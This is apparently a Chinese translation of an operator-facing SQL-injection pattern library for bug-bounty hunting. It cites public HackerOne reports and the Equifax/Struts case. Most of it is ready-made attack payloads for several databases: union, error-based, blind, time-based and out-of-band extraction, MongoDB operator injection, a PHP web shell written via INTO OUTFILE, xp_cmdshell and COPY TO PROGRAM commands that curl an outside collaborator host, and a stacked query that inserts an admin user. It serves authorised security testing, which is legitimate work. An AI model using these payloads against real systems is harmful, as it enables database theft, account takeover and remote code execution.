> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/disclosed-reports/hunt-sqli.md](../../disclosed-reports/hunt-sqli.md)

# hunt-sqli — 模式库

> `hunt-sqli` 背后的模式与可验证的公开示例。面向操作者的参考，而非完整枚举。引用的示例是任何读者都可搜索并验证的广泛讨论公开案例；未引用的模式是来自公开赏金披露、CVE 和数据库文档的通用操作者知识积累。

SQL 注入自 2003 年以来一直在 OWASP Top 10 上，并且每当出现时仍支付榜首级别的赏金，因为证明是明确无误的（返回了本不应返回的行、可测量的时间差、来自 `information_schema` 的字符串），且爆炸半径是应用背后的整个数据层。下面的模式按*信号通道*组织——基于错误、布尔盲注、时间盲注、带外、二阶和操作符注入——因为在 2025 年“单引号打破页面”的日子大多已过去，操作者靠知道哪个通道能穿透框架、WAF 和输入过滤器来取胜。

## 引用的公开示例

### Apache Struts OGNL 注入（CVE-2017-5638）——Equifax 级数据外泄

- **来源：** Apache Software Foundation 安全公告，2017 年 3 月，S2-045 / S2-046。CVE-2017-5638。CISA 已知被利用漏洞目录。Equifax 事后复盘（美国政府问责局报告 GAO-18-559）引用此 CVE 作为泄露约 1.47 亿条记录的入侵入口点。
- **模式形态：** 严格来说这是 Jakarta multipart 解析器中的 OGNL 注入，而非 SQL 注入——但它应出现在任何 SQLi 模式库中，因为操作者教训完全相同：_攻击者控制的字节到达了应用从未宣传面向用户输入的解析器_。`Content-Type` 头被 OGNL 求值器解析，由此产生的代码执行被用于直接查询后端数据库，完全不需要任何应用级查询。
- **关键技巧：** 当应用对经典 `' OR 1=1` 已加固时，攻击者停止与 WAF 对抗并深入一层——通过反序列化、OGNL、SpEL、JNDI 或任何可到达的表达式语言直接访问数据库。Equifax 模式是经典证明：“我们在所有地方使用预处理语句”在存在同级 RCE 时并不能保护数据层。
- **为什么重要：** 始终用来自 `hunt-ssti` 和 `hunt-rce` 的等效模板注入 / 表达式语言探测交叉测试 SQLi 候选。相同输入向量，不同解析器，通常更高赏金。

### OWASP SQL Injection Prevention Cheat Sheet（经典预防参考）

- **来源：** OWASP Foundation，SQL Injection Prevention Cheat Sheet，owasp.org/www-project-cheat-sheets/。由 OWASP cheat-sheet 项目领导层多年编写和评审；在 Python、Java、.NET、Node、Ruby 和 PHP 的框架文档中被引用。
- **模式形态：** 该 cheat sheet 枚举了*唯一*安全的原语——参数化查询 / 预处理语句、带绑定参数的存储过程、对非参数化标识符（表名、ORDER BY 列）的允许列表输入验证，以及从不拼接的 ORM 构造。其他任何东西都推定为不安全。
- **关键技巧：** 操作者价值是该 cheat sheet 的*反面*——对文档推荐的每个“安全模式”，识别 grep 可在源码中找到的对应不安全模式：`"SELECT ... " + var`、`f"SELECT ... {var}"`、SQL 字符串构建器中的字符串插值、无法绑定而靠手工转义的 ORDER BY 子句。
- **为什么重要：** 当你有源码访问权（灰盒、公开 GitHub 镜像、泄露的 `.git` 目录）时，grep 该 cheat sheet 的反模式，你会经常发现动态扫描器遗漏的 SQLi 候选。

### HackerOne hacktivity——跨 GitHub、Uber、Shopify、Verizon 的广泛记录 SQLi 披露

- **来源：** HackerOne 的公开 hacktivity feed（hackerone.com/hacktivity）包含跨主要项目的数百个 SQLi 披露。该类作为类别有充分记录——引用已披露报告的主体，而非个别报告 ID（披露状态可能变化）。
- **模式形态：** 公开披露中反复出现的形态：一个*不明显*的参数（HTTP 头、二阶字段、JSON 子对象）到达了主参数验证层从未检查的查询构造。跨项目反复出现的典型示例：跟踪子域参数、企业 WordPress 安装上的第三方插件、外部暴露的内部管理工具（Airflow、GitLab、Jenkins）、补丁节奏较慢的区域 `.cn` / `.co` / `.io` 变体。
- **关键技巧：** 挖掘*攻击面外围*。`api.target.com` 上的旗舰 API 已经过十年渗透测试加固。`events.target.com` 上运行无人维护 WordPress 插件的营销站点则没有。
- **为什么重要：** SQLi 作为类别仍然支付，因为新攻击面被添加的速度快于旧攻击面被审计的速度。侦察纪律（子域枚举、参数挖掘、JS 包收集）决定你是否能找到候选。

### MSSQL `xp_dirtree` UNC 路径 OOB 外泄（广泛记录的操作者模式）

- **来源：** Microsoft SQL Server 文档关于未文档化的 `xp_dirtree` 和 `xp_fileexist` 扩展存储过程。通过 UNC 路径的 OOB 外泄模式在 PortSwigger Web Security Academy SQLi 实验、MSSQL 渗透测试 cheat sheet 和 `sqlmap` 源码中被引用。
- **模式形态：** 当布尔盲注和时间盲注在 MSSQL 后端上都嘈杂时，操作者升级到通过 `EXEC master..xp_dirtree '\\\\<collab>\\x'` 的 OOB。MSSQL 服务账户向攻击者控制的主机发起 SMB / DNS 查询。仅 DNS 的 OOB（无 SMB）就足以验证。
- **关键技巧：** 跨数据库 OOB 原语不同。MSSQL → `xp_dirtree`。Oracle → `UTL_HTTP.REQUEST` 或 `HTTP_URI_TYPE` 或 `DBMS_LDAP.INIT`。PostgreSQL → `COPY ... TO PROGRAM`（RCE 级）或 `dblink_connect`。MySQL → Windows 主机上的 `LOAD_FILE('\\\\<collab>\\x')`，Linux 上更难。
- **为什么重要：** 快速网络上的时间盲注不可靠——5 秒睡眠在云前端目标上被网络抖动从统计上冲掉。OOB 给出干净的二元信号：有回调或无回调。

---

### 未验证参数 → SQL 注入 → 数据提取

- **来源：** 报告页面上的未验证参数允许读取 SQL 数据（<https://hackerone.com/reports/383127>，$25,000）；公开仪表板端点中的 SQL 注入（<https://hackerone.com/reports/297478>）；CMS 插件中的 SQLi（<https://hackerone.com/reports/273946>，$4,500）。
- **模式形态：** 请求参数（搜索、过滤、id、排序、XML/报告生成器）未参数化即被拼接进 SQL 查询。随后进行经典的基于 union、基于错误或布尔/时间盲注的任意表提取。
- **关键技巧：** 用 `'`、`"`、`)` 和布尔对（`1 AND 1=1` 对比 `1 AND 1=2`）模糊测试每个参数（包括头、JSON 字段和 XML 值）；确认差异。对盲注使用时间延迟；对堆叠查询测试数据库的分隔符。遗留报告/导出端点（`*.php?...xml`）是反复出现的高价值点位。
- **为什么重要：** 直接数据库读取；在扫描器遗漏的遗留/合作伙伴端点上仍支付顶级赏金（此处 $25k）。

### 后端服务 / ORM 层中的 SQLi

- **来源：** 由 MS SQL Server 支持的 Web 服务中的 SQL 注入（<https://hackerone.com/reports/531051>）。
- **模式形态：** 注入不在明显的 Web 表单中，而在下游服务、ORM 原始查询逃生舱，或信任上游提供值的内部 API 中。数据库引擎（MSSQL/Postgres/MySQL）决定利用原语（堆叠查询、`xp_cmdshell`、`COPY ... TO PROGRAM`）。
- **关键技巧：** 追踪流向内部服务的参数；测试 ORM 原始查询端点和搜索 DSL。识别引擎（错误字符串、时序）以选择正确的升级路径（MSSQL `xp_cmdshell` → RCE）。
- **为什么重要：** 后端 SQLi 常通过数据库特定特性升级到 RCE；与 `hunt-rce` 重叠。

### 更多已公开披露报告（本类）

更多体现上述模式的高信号公开披露；请阅读来源以了解完整技术。

- <https://hackerone.com/reports/403616> — $4500
- <https://hackerone.com/reports/2051931> — $4134
- <https://hackerone.com/reports/150156> — $4000
- <https://hackerone.com/reports/2646493> — $4263
- <https://hackerone.com/reports/1044716> — $2000
- <https://hackerone.com/reports/125932> — $3000
- <https://hackerone.com/reports/952501> — $2000
- <https://hackerone.com/reports/761304> — $0
- <https://hackerone.com/reports/206872> — $2500
- <https://hackerone.com/reports/476150> — $2500
- <https://hackerone.com/reports/838855> — $2000
- <https://hackerone.com/reports/836079> — $2000
- <https://hackerone.com/reports/1895277> — $2400
- <https://hackerone.com/reports/298176> — $2000
- <https://hackerone.com/reports/962889> — $0
- <https://hackerone.com/reports/592400> — $0
- <https://hackerone.com/reports/549355> — $0
- <https://hackerone.com/reports/361623> — $1500
- <https://hackerone.com/reports/300176> — $1000
- <https://hackerone.com/reports/1039315> — $0
- <https://hackerone.com/reports/1224660> — $0
- <https://hackerone.com/reports/358669> — $1000
- <https://hackerone.com/reports/258582> — $1000
- <https://hackerone.com/reports/297534> — $1000
- <https://hackerone.com/reports/301257> — $1000

## 模式库

### 经典基于 union 的提取

- **何时怀疑：** 数字或字符串参数被反射进查询，其结果集在响应中渲染（搜索、列表、过滤）。插入引号产生 500 或可见错误片段。
- **测试：** 通过 `' ORDER BY 1--`、`' ORDER BY 2--`……递增直到出错来确定列数。然后使用匹配列数的 `' UNION SELECT NULL,NULL,NULL--`。逐步将 NULL 替换为 `1`、`'a'`、`database()`、`version()`、`current_user`，然后从 `information_schema.tables WHERE table_schema=database()` 取 `group_concat(table_name)`。
- **验证：** 渲染响应在只有通过 UNION 才能到达的位置包含注入字面量（例如 `MySQL 8.0.36`）。通过统计抽样确认——五个干净基线请求、五个注入请求，标记只出现在注入响应中。
- **赏金级别理由：** 当到达的表持有 PII 或认证材料时为严重；否则为高。基于 union 是最干净的证明，因此研判人员会无争议接受。

### 基于错误的提取（MSSQL / Oracle / Postgres / MySQL）

- **何时怀疑：** 发送畸形输入时服务器返回数据库错误文本或堆栈跟踪片段。`customErrors` 关闭、调试模式开启，或框架泄露 `SqlException` 消息。
- **测试：** 引擎特定的错误强制 payload：
  - **MSSQL：** `' AND 1=CONVERT(int,(SELECT @@version))--`——错误返回 `Conversion failed when converting the nvarchar value 'Microsoft SQL Server 2019...' to data type int.`
  - **Oracle：** `' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT user FROM dual))--` 或较旧的 `' AND 1=UTL_INADDR.GET_HOST_NAME((SELECT user FROM dual))--`。
  - **PostgreSQL：** `' AND 1=CAST((SELECT version()) AS int)--`——错误包含版本字符串。
  - **MySQL (5.x)：** `' AND extractvalue(1,concat(0x7e,(SELECT version())))--` 或 `' AND updatexml(1,concat(0x7e,(SELECT version())),1)--`。
- **验证：** 数据库字符串逐字出现在响应中错误消息内——明确无误的证明。
- **赏金级别理由：** 严重。基于错误的提取通常比 UNION 更快（无需列数）并产生无歧义 PoC 文本。

### 通过响应体差异的布尔盲注

- **何时怀疑：** 无可见错误、无渲染查询结果，但底层布尔值变化时响应*内容*变化（例如“Welcome back”对比“Invalid login”，或项目数量，或 CSS 类）。
- **测试：** 配对真/假探测——`' AND 1=1--` 对比 `' AND 1=2--`。如果响应体以*内容有意义*的方式不同（不只是时间戳或 CSRF 令牌），则布尔可观测。逐位提取：`' AND ASCII(SUBSTRING((SELECT password FROM users WHERE id=1),1,1))>64--`。
- **验证：** 响应体差异规则——用 `diff <(curl ... true) <(curl ... false)` 对比两个响应，并确认差异在 10 对配对请求间稳定。在相同输入上随机翻转的差异是噪声，不是布尔预言机。
- **赏金级别理由：** 高到严重。比 union 慢，但能穿透大多数过滤器。

### 时间盲注（跨数据库）

- **何时怀疑：** 布尔差异不可见（响应始终 200 且响应体相同）但查询仍在执行。
- **测试：**
  - **MySQL：** `' AND SLEEP(5)--` 或 `' AND IF(1=1, SLEEP(5), 0)--`。
  - **PostgreSQL：** `'; SELECT pg_sleep(5)--` 或 `' AND (SELECT 1 FROM pg_sleep(5)) IS NOT NULL--`。
  - **MSSQL：** `'; WAITFOR DELAY '0:0:5'--` 或 `' IF (1=1) WAITFOR DELAY '0:0:5'--`。
  - **Oracle：** `' AND 1=(DBMS_PIPE.RECEIVE_MESSAGE(('a'),5))--`。
  - **SQLite：** 通过 `RANDOMBLOB(100000000)` 烧 CPU——SQLite 没有原生 sleep。
- **验证：** 统计抽样——运行 10 个基线（无 payload）和 10 个注入请求。注入响应时间均值必须超过基线均值至少睡眠时长并具置信度（标准差 < sleep/3）。单个慢响应不是证明；十个可靠缓慢的响应才是。
- **赏金级别理由：** 高到严重。基于时间是最慢的通道；仅在统计确认后报告，绝不在单次观察上报告。

### 通过 DNS / SMB 的带外外泄（MSSQL、Oracle、PostgreSQL）

- **何时怀疑：** 基于时间嘈杂、网络抖动冲掉信号，或你希望获得无歧义的二元 OOB 回调。
- **测试：**
  - **MSSQL：** `'; EXEC master..xp_dirtree '\\\\<collab-subdomain>\\x'--`——从 MSSQL 服务账户触发 `<collab-subdomain>` 的 DNS 查询。
  - **Oracle：** `' AND 1=UTL_HTTP.REQUEST('http://<collab>/')--` 或 `' AND 1=(SELECT DBMS_LDAP.INIT('<collab>',80) FROM dual)--`。
  - **PostgreSQL：** `'; COPY (SELECT '') TO PROGRAM 'curl http://<collab>/'--`（RCE 级，需要超级用户）或 `'; SELECT dblink_connect('host=<collab> user=a dbname=a')--`。
  - **MySQL：** `' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\',(SELECT password FROM users LIMIT 1),'.<collab>\\\\x'))--`——将数据外泄到 DNS 主机名中（仅 Windows 主机）。
- **验证：** 每个 sink 具有唯一子标签的 Collaborator DNS 交互（`mssql-1.<collab>`、`oracle-search.<collab>`）——消除关于哪个参数触发的歧义。
- **赏金级别理由：** 数据库超级用户时为严重。仅 DNS 的 OOB 即使无外泄，在时序不可靠时也是干净的 SQLi 证明。

### 二阶 SQL 注入（先存储后触发）

- **何时怀疑：** 应用存储用户输入（注册表单、资料字段、评论、支持工单），随后将该存储值重放进出查询（管理搜索、计划报告、日志分析流水线）。
- **测试：** 注册用户名 `admin'--` 或 `' OR 1=1--`。触发二阶代码路径（访问管理 UI、触发计划作业、等待摘要邮件）。观察注入在检索时而非存储时触发。
- **验证：** 在*第二个*代码路径上发生 OOB 回调或布尔/时间效果，且存储的 payload 在数据库中未改变。
- **赏金级别理由：** 严重。二阶通常完全绕过输入验证层，因为验证在首次写入时运行，而非后续读取时。

### 基于头的注入（User-Agent、Cookie、X-Forwarded-For）

- **何时怀疑：** 应用将请求记录到 SQL 表（审计日志、分析、速率限制表）。头被记录时未参数化。通常直到日志重放或管理搜索代码路径运行才可见。
- **测试：** `User-Agent: ' AND SLEEP(5)--`。通过日志重放端点（管理仪表板、日志搜索、分析）的时序确认——*而非*在仅存储该值的原始请求上。
- **验证：** 次级代码路径上的 OOB 回调或时间差。同时确认原始请求以基线速度返回，以排除 WAF 侧时序。
- **赏金级别理由：** 高到严重。绕过每个以参数为中心的 WAF 规则，因为头被视为“可信的服务端元数据”。

### ORDER BY / GROUP BY 子句注入（不可参数化的列）

- **何时怀疑：** UI 中的可排序列列表（`sort=price`、`order=desc`）。列名无法绑定——开发者要么对其使用允许列表，要么通过拼接构建子句。
- **测试：** `sort=(CASE WHEN (SELECT version() LIKE 'PostgreSQL%') THEN 1 ELSE (SELECT 1 UNION SELECT 2) END)`——仅在 PostgreSQL 上当布尔为真时产生运行时错误（标量上下文中子查询返回多行）。
- **验证：** 布尔通道错误随真/假分支出现/消失。用五对配对请求确认。
- **赏金级别理由：** 高。大多数 WAF 漏掉 ORDER BY 上下文，因为它们在寻找 `WHERE` 子句内的关键字。

### MongoDB / NoSQL 操作符注入

- **何时怀疑：** Node.js + MongoDB 栈。带用户名/密码字段的 JSON 请求体。PHP / Express 接受查询字符串中的 `param[$ne]=value`（Express body-parser 自动转换为对象）。
- **测试：** 认证绕过——`{"username":{"$ne":null},"password":{"$ne":null}}` 返回集合中第一个用户。数据提取——`{"username":{"$regex":"^a"},"password":{"$ne":null}}` 并逐位迭代。`$where` 中的代码注入——`{"$where":"this.username == 'admin' && this.password.length > 0"}`（仅在带 `--javascriptEnabled` 的 MongoDB 上）。
- **验证：** 无需有效密码登录成功，或 `$regex` 枚举每次一个前缀字符地得到用户名。
- **赏金级别理由：** 认证绕过时为严重。仅数据枚举时为高。

### MongoDB 上的 `$where` JavaScript 注入

- **何时怀疑：** MongoDB ≤ 4.4 带 `--javascriptEnabled`（遗留安装的默认值）。接受来自用户输入的 `$where` 的搜索端点。
- **测试：** `{"$where":"sleep(5000) || 1==1"}`——服务端 JS 睡眠。确认在数据库进程中执行代码。
- **验证：** 与 SQL 时间盲注相同的统计时序。
- **赏金级别理由：** 严重。`$where` 实际上是在数据库服务器上 eval。

### JSON 路径 / GraphQL where 注入（对象形态查询）

- **何时怀疑：** 现代 API 接受 JSON 形式的 `where` 子句：`{"where":{"id":{"_eq":1}}}`。Hasura、PostgREST、Apollo+Prisma、Strapi。
- **测试：** 添加非预期操作符——`{"where":{"role":{"_eq":"admin"}}}` 检索管理员行；`{"where":{"password_hash":{"_starts_with":"a"}}}` 枚举 schema 声明为不可选择的列。解析器层的授权常遗漏字段级检查。
- **验证：** 响应包含当前会话不应看到的数据（跨租户或更高角色行）。
- **赏金级别理由：** 当该层信任 where 子句形态时为严重。

### `LOAD DATA LOCAL INFILE` / `INTO OUTFILE` 文件原语

- **何时怀疑：** MySQL 且已确认完整 SQLi。`--secure-file-priv` 为空或设置为可写目录。Web 根目录对 MySQL 用户可写。
- **测试：** `' UNION SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/shell.php'--`。然后 `GET /shell.php?c=id`。
- **验证：** Shell 文件可通过 HTTP 到达，命令输出被反射。
- **赏金级别理由：** 严重（从 SQLi 升级到 RCE）。

### MSSQL `xp_cmdshell` → RCE

- **何时怀疑：** MSSQL 且已确认完整 SQLi，处于 `sa` 或 sysadmin 等效上下文。
- **测试：** `'; EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;--` 然后 `'; EXEC xp_cmdshell 'curl http://<collab>/'--`。
- **验证：** OOB 回调证明以 MSSQL 服务账户身份执行命令。
- **赏金级别理由：** 严重。在数据库主机上取得 RCE，权限取决于服务运行身份（常为 `NETWORK SERVICE` 或更糟——遗留安装上为 `LOCAL SYSTEM`）。

### PostgreSQL `COPY ... FROM PROGRAM` → RCE

- **何时怀疑：** PostgreSQL ≥ 9.3 且已确认完整 SQLi，当前用户有 `pg_execute_server_program` 角色或是超级用户。
- **测试：** `'; CREATE TABLE x(c text); COPY x FROM PROGRAM 'curl http://<collab>/';--` 或 `'; COPY (SELECT '') TO PROGRAM 'id > /tmp/x';--`。
- **验证：** OOB 回调或文件系统产物。
- **赏金级别理由：** 严重。

### 堆叠查询注入

- **何时怀疑：** 连接器支持每次调用多条语句。PHP `mysqli_multi_query`、Node `mysql2` 带 `multipleStatements: true`、.NET `SqlCommand`（默认开启）。
- **测试：** `1; INSERT INTO users(username, role) VALUES ('attacker', 'admin');--`。通过以新用户登录验证。
- **验证：** 副作用在数据库状态中持续存在。
- **赏金级别理由：** 严重。常为未认证权限提升。

---

## 反模式（误报陷阱）

### 将畸形输入导致的 500 错误声称为 SQLi

- **看起来像：** 你插入单引号，服务器返回 500。你假设引号打破了查询。
- **实际上是：** 输入验证层在构造任何查询之前抛出异常。框架通常对畸形请求体、不匹配 JSON、类型强制失败，或禁用严格模式但仍验证的正则抛出 500。
- **如何证伪：** **响应体差异规则。** 比较该 500 的响应体与*故意无效*的非 SQL 输入（例如参数设为 10MB 随机字符串，或整数位置放 emoji）产生的 500。如果两个 500 包含相同通用错误页面，该 500 对查询毫无说明。报告前添加阳性测试——带统计时序的 `' AND SLEEP(5)--`。

### 应用静默剥离/转义时却将响应差异声称为 SQLi

- **看起来像：** `?id=1` 返回与 `?id=1' AND 1=1--` 相同的响应体，但 `?id=1' AND 1=2--` 返回不同响应体。看起来像布尔预言机。
- **实际上是：** 应用可能剥离 `'` 之后的一切并重新以 `?id=1` 执行查询，因此“真”分支匹配基线。“假”分支不同是因为相同的剥离产生了不同的剥离输出（或输入验证器仅对更长的第二个 payload 返回固定错误模板）。
- **如何证伪：** 无引号地双向运行布尔——直接以整数 `1 AND 1=1` 对比 `1 AND 1=2`。如果带引号和不带引号形式给出相同差异信号，你有真实布尔。如果只有带引号形式如此，你可能观察的是剥离流水线而非查询。用时序确认——真实布尔注入配 `SLEEP(5)` 产生时间差；剥离产物不会。

### 响应中的“MySQL 错误”字符串是 WAF，而非后端

- **看起来像：** 响应体包含 `You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version...`。看起来像真实数据库错误泄露。
- **实际上是：** 许多 WAF（ModSecurity OWASP CRS、Akamai、Cloudflare 自定义规则）返回*伪造* MySQL 错误消息作为欺骗 / 金丝雀。实际后端可能是 PostgreSQL、SQL Server，或根本没有 SQL。
- **如何证伪：** 通过阳性非 WAF 信号确认后端——_只有_ MySQL 接受的引擎特定语法（例如 `'; SELECT @@version;--` 返回 MySQL 格式版本）作为真实查询成功。如果每个“错误”无论 payload 形态都相同，且你看不到任何阳性引擎信号，该错误是 WAF 阻止页面上的装饰。

### 将网络抖动导致的时间差声称为时间盲注

- **看起来像：** 你的 `SLEEP(5)` 请求耗时 6 秒；基线耗时 1 秒。看起来 5 秒睡眠触发了。
- **实际上是：** 单次观察。云前端目标在负载下常有 1–10 秒响应时间方差。
- **如何证伪：** **统计抽样。** 发送 10 个基线和 10 个注入请求。计算均值和标准差。如果 `mean(injected) - mean(baseline) < sleep_duration` 或标准差超过 `sleep_duration / 3`，信号是噪声。切换到 OOB（`xp_dirtree`、`UTL_HTTP`、DNS 外泄）进行二元确认。标记纪律：为每个请求标记唯一 cookie/参数，使服务端速率限制无法混淆它们。

### 将 `' OR '1'='1` 登录成功声称为通过 SQLi 的 ATO

- **看起来像：** 登录表单，payload `admin' OR '1'='1--` 返回 200 和会话 cookie。看起来像 SQLi 认证绕过。
- **实际上是：** 许多现代登录端点无论输入如何都返回 200 和“通用失败”响应体且*无*会话 cookie——以避免用户枚举。该 200 不是成功登录。
- **如何证伪：** 在可疑“绕过”之后，用返回的 cookie 请求已认证端点（`GET /api/me`）。如果响应是 401 或“anonymous”，未发生认证。服务器策略 vs. 状态——服务器*说*“ok”但*状态*显示无会话。在声称 ATO 前要求已认证状态证明（返回的邮箱、余额、资料）。
